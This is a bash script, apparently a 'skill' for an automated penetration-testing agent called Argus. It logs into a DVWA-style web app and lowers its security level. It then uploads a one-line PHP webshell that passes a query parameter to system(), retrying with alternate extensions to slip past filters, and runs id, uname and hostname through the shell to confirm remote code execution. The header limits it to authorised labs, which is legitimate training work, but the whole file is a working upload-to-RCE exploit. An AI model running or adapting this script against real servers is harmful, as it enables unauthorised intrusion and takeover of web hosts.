#!/usr/bin/env bash
# =============================================================================
# Argus Shell Skill: upload_rce.sh
# Upload a PHP webshell through a DVWA-style upload form and prove execution.
# Usage: upload_rce.sh <login_url> <upload_url> <webshell_url> <username> <password>
# Uses curl with cookie session. Authorized labs only.
# =============================================================================
set -uo pipefail

LOGIN_URL="${1:-}"
UPLOAD_URL="${2:-}"
WEBSHELL_URL="${3:-}"
USER="${4:-admin}"
PASS="${5:-password}"
COOKIE_JAR="$(mktemp)"

if [[ -z "$LOGIN_URL" || -z "$UPLOAD_URL" || -z "$WEBSHELL_URL" ]]; then
    echo "usage: $0 <login_url> <upload_url> <webshell_url> [username] [password]" >&2
    exit 2
fi

cleanup() { rm -f "$COOKIE_JAR"; }
trap cleanup EXIT

say() { printf '%s\n' "$*"; }

echo "[upload_rce] target=$LOGIN_URL user=$USER"

# ---------- login ----------
TOKEN="$(curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$LOGIN_URL" 2>/dev/null | \
    grep -oE "user_token'[[:space:]]+value='[^']+'" | head -1 | sed "s/.*value='//;s/'//")"
curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" -L \
    -d "username=$USER&password=$PASS&Login=Login&user_token=$TOKEN" \
    "$LOGIN_URL" >/dev/null 2>&1

# ---------- set security low ----------
curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$LOGIN_URL/login.php" >/dev/null 2>&1
curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" -b "security=low" "$LOGIN_URL/security.php" >/dev/null 2>&1

# ---------- upload plain .php ----------
SHELL='<?php system($_GET["c"]); ?>'
UP="$(curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" -L \
    -F "MAX_FILE_SIZE=100000" \
    -F "uploaded=@-;type=application/x-php;filename=argus.php" \
    -F "Upload=Upload" \
    "$UPLOAD_URL" <<< "$SHELL" 2>/dev/null)"

if echo "$UP" | grep -qi 'succes\|uploaded\|argus.php'; then
    echo "upload_rce.uploaded	ok	argus.php"
else
    # try alternate extensions
    for ext in phtml php5 pht; do
        UP="$(curl -sS -c "$COOKIE_JAR" -b "$COOKIE_JAR" -L \
            -F "MAX_FILE_SIZE=100000" \
            -F "uploaded=@-;type=application/x-php;filename=argus.$ext" \
            -F "Upload=Upload" \
            "$UPLOAD_URL" <<< "$SHELL" 2>/dev/null)"
        if echo "$UP" | grep -qi 'succes\|uploaded\|argus.'; then
            echo "upload_rce.uploaded	ok	argus.$ext"
            break
        fi
    done
fi

# ---------- prove execution ----------
PROOF="$(curl -sS --max-time 15 --get --data-urlencode 'c=id; uname -a; hostname' "$WEBSHELL_URL" 2>/dev/null)"
if echo "$PROOF" | grep -E 'uid=[0-9]+' >/dev/null 2>&1; then
    echo "upload_rce.exec	confirmed	$WEBSHELL_URL	command execution proven"
else
    echo "upload_rce.exec	failed	$WEBSHELL_URL	no execution output"
fi

echo "[upload_rce] done"
